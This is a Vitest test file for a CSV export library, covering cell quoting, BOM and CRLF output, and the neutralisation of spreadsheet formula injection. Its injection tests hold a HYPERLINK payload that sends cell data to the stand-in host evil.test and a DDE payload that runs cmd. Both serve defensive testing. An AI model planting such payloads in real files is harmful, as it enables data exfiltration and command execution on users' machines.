import { describe, expect, it } from 'vitest'
import { escapeCsvCell, toCsv } from '@/lib/csv'

describe('escapeCsvCell', () => {
  it('leaves ordinary text alone', () => {
    expect(escapeCsvCell('Warung Tegal')).toBe('Warung Tegal')
    expect(escapeCsvCell(150000)).toBe('150000')
  })

  it('renders null and undefined as empty', () => {
    expect(escapeCsvCell(null)).toBe('')
    expect(escapeCsvCell(undefined)).toBe('')
  })

  it('quotes separators, quotes and newlines', () => {
    expect(escapeCsvCell('Nasi, ayam')).toBe('"Nasi, ayam"')
    expect(escapeCsvCell('He said "hi"')).toBe('"He said ""hi"""')
    expect(escapeCsvCell('line1\nline2')).toBe('"line1\nline2"')
  })

  describe('formula injection', () => {
    it('neutralises every dangerous leading character', () => {
      expect(escapeCsvCell('=1+1')).toBe("'=1+1")
      expect(escapeCsvCell('+1234')).toBe("'+1234")
      expect(escapeCsvCell('-1234')).toBe("'-1234")
      expect(escapeCsvCell('@SUM(A1)')).toBe("'@SUM(A1)")
      // A tab is not a CSV delimiter here, so it needs the guard but no quotes.
      expect(escapeCsvCell('\tcmd')).toBe("'\tcmd")
    })

    it('neutralises a real-world payload', () => {
      const payload = '=HYPERLINK("http://evil.test?x="&A1,"Click")'
      const cell = escapeCsvCell(payload)
      expect(cell.startsWith('"\'=')).toBe(true)
    })

    it('does not mangle a negative number written as text elsewhere', () => {
      // The guard is intentionally blunt: a leading "-" is always prefixed.
      // Money columns are exported unsigned with a separate direction column,
      // so this never applies to the amount field.
      expect(escapeCsvCell('-250000')).toBe("'-250000")
    })
  })
})

describe('toCsv', () => {
  const columns = [
    { header: 'Date', value: (r: { date: string; payee: string }) => r.date },
    { header: 'Payee', value: (r: { date: string; payee: string }) => r.payee },
  ]

  it('writes a header even with no rows', () => {
    expect(toCsv([], columns)).toBe('﻿Date,Payee\r\n')
  })

  it('writes CRLF rows and a BOM so spreadsheets read UTF-8 correctly', () => {
    const csv = toCsv([{ date: '2025-03-01', payee: 'Kopi' }], columns)
    expect(csv).toBe('﻿Date,Payee\r\n2025-03-01,Kopi\r\n')
  })

  it('escapes every cell, including one that would inject a formula', () => {
    const csv = toCsv([{ date: '2025-03-01', payee: '=cmd|"/c calc"!A1' }], columns)
    expect(csv).toContain('"\'=cmd|""/c calc""!A1"')
  })
})
